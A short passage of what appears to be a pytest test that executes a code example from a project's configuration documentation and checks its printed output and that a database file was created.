    exec(compile(example, "docs/configuration.md", "exec"), {"__name__": "__main__"})

    assert "completed the notes say friday" in capsys.readouterr().out
    assert settings.squad_db.exists()
